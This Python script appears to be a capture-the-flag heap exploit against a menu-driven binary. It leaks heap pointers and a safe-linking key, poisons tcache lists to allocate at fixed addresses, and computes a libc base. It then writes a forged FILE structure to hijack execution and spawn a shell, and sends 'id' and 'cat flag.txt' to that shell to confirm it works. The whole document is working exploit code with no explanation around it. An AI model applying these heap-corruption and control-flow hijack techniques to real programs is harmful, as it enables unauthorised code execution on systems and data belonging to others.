import sys
sys.path.insert(0,'.')
from raw import C
from exploit_lib import dump,u64,p64
SZ=1024; SZ2=32
def run(shift, trigger):
    c=C(); c.add(0,SZ,b'A'*SZ); c.add(1,SZ,b'B'*SZ); c.delete(0); c.delete(1)
    m0=u64(dump(c.show(0))); key=u64(dump(c.show(0)),8); m1=u64(dump(c.show(1)))
    hi=m0; ch0=m1^m0; ch1=ch0+0x410
    c.edit(1,p64(hi^0x404070)+p64(key)); c.add(2,SZ,b'Z'*SZ); c.add(3,SZ,b'\x00'*8)
    base=u64(dump(c.show(3)),16)-0x2355c0
    f=bytearray(0x100)
    f[0:8]=b'  sh\x00\x00\x00\x00'
    f[0x20:0x28]=p64(0); f[0x28:0x30]=p64(1)
    f[0x88:0x90]=p64(ch1+0x10)
    f[0xa0:0xa8]=p64(ch1-0x10)
    f[0xc0:0xc8]=p64(1 if not shift else 0)
    f[0xd8:0xe0]=p64(base+0x233228-(0x20 if shift else 0))
    f[0x08:0x10]=p64(0); f[0x20:0x28]=p64(0)
    f[0xd0:0xd8]=p64(ch1)
    f[0x68:0x70]=p64(base+0x5c4c0)
    c.edit(2,bytes(f).ljust(SZ,b'\x00'))
    c.add(4,SZ2,b'C'*SZ2); c.add(5,SZ2,b'D'*SZ2); c.delete(4); c.delete(5)
    n0=u64(dump(c.show(4))); k2=u64(dump(c.show(4)),8)
    c.edit(5,p64(n0^0x404080)+p64(k2)); c.add(6,SZ2,b'E'*SZ2)
    r=c.add(7,SZ2,p64(ch1)+p64(0))
    print("shift",shift,"trigger",trigger,"add7",repr(r[:40]) if r else "CRASH")
    if not r: return
    if trigger=='exit': c.send(b'5\n')
    c.s.settimeout(1)
    try: o=c.s.recv(8192)
    except: o=b''
    c.send(b'echo PWNED_MARKER; id; cat flag.txt 2>/dev/null\n')
    try: o2=c.s.recv(8192)
    except: o2=b''
    print("  out",repr(o[:100]),"shell",repr(o2[:200]))
for shift in [True,False]:
    for trig in (['auto'] if shift else ['exit']):
        run(shift,trig)
